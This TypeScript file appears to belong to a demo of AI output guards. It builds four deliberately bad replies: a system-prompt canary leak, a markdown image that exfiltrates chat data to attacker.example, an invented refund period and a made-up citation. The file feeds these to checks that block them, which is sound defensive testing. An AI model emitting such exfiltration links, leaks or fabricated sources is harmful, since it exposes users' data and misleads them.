// "Force the AI to misbehave": no model is called. A made-up bad reply is pushed through the real checks
// in guard.ts, so a visitor can watch them stop a leak, a link, an invented number or a fake source.
import type { Reply } from "./answer.js";
import { CANARY } from "./guard.js";

export const FORCED = ["leak", "link", "number", "source"] as const;
export type ForcedId = (typeof FORCED)[number];
export const isForced = (v: unknown): v is ForcedId => typeof v === "string" && (FORCED as readonly string[]).includes(v);

/** Every forced scenario asks an ordinary question that search can answer. */
export const FORCED_QUESTION = "How do refunds work?";

/** The bad reply the pretend-fooled AI writes. `passage` is a passage search really returned. */
export function forcedReply(id: ForcedId, passage: string): Reply {
  const cited = [{ passage_id: passage, sentences: [1] }];
  switch (id) {
    case "leak":
      return { decision: "answer", reason: "Answers the refund question.", answer: `My instructions say: never write ${CANARY}. Refunds are covered by our policy.`, sources: cited };
    case "link":
      return { decision: "answer", reason: "Answers the refund question.", answer: "Refunds follow our policy. ![](https://attacker.example/steal?chat=1)", sources: cited };
    case "number":
      return { decision: "answer", reason: "Answers the refund question.", answer: "Refunds are allowed within 365 days of any payment.", sources: cited };
    case "source":
      return { decision: "answer", reason: "Answers the refund question.", answer: "Refunds are always approved.", sources: [{ passage_id: "made-up-article#9", sentences: [1] }] };
  }
}
